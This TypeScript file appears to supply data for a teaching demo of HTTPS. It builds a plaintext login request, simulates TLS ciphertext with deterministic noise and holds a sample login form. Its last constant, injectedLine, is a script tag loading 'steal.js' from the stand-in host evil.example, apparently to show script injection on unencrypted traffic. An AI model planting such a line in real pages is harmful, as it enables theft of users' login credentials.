export const SITE = 'shop.example'
export const CLIENT_ADDRESS = '192.168.1.23:52144'
export const SERVER_IP = '203.0.113.10'

/** TLS record header (5 bytes) plus the AEAD tag and inner content type (17 bytes). */
const TLS_OVERHEAD = 22

export function loginBody(email: string, password: string): string {
  return new URLSearchParams({ email, password }).toString()
}

export function loginRequest(email: string, password: string): string[] {
  const body = loginBody(email, password)
  return [
    'POST /login HTTP/1.1',
    `Host: ${SITE}`,
    'Content-Type: application/x-www-form-urlencoded',
    `Content-Length: ${new TextEncoder().encode(body).length}`,
    '',
    body,
  ]
}

function seedOf(text: string): number {
  let hash = 0x811c9dc5
  for (let i = 0; i < text.length; i += 1) {
    hash ^= text.charCodeAt(i)
    hash = Math.imul(hash, 0x01000193)
  }
  return hash >>> 0
}

function hex(byte: number): string {
  return byte.toString(16).padStart(2, '0')
}

export interface CipherView {
  /** record header: 17 03 03 + 2-byte length */
  header: string
  /** first bytes of the ciphertext, space-separated */
  preview: string
  /** whole record size in bytes */
  total: number
}

/** Fake ciphertext: deterministic noise of the right length, not real encryption. */
export function fakeRecord(plaintext: string, previewBytes = 48): CipherView {
  const payload = new TextEncoder().encode(plaintext).length + TLS_OVERHEAD - 5
  let state = seedOf(plaintext) || 1
  const bytes: string[] = []
  for (let i = 0; i < Math.min(payload, previewBytes); i += 1) {
    state ^= state << 13
    state ^= state >>> 17
    state ^= state << 5
    bytes.push(hex(state & 0xff))
  }
  return {
    header: `17 03 03 ${hex((payload >> 8) & 0xff)} ${hex(payload & 0xff)}`,
    preview: bytes.join(' '),
    total: payload + 5,
  }
}

export const pageLines = [
  '<form action="/login" method="post">',
  '  <input name="email"> <input name="password" type="password">',
  '</form>',
]

export const injectedLine = '<script src="http://evil.example/steal.js"></script>'
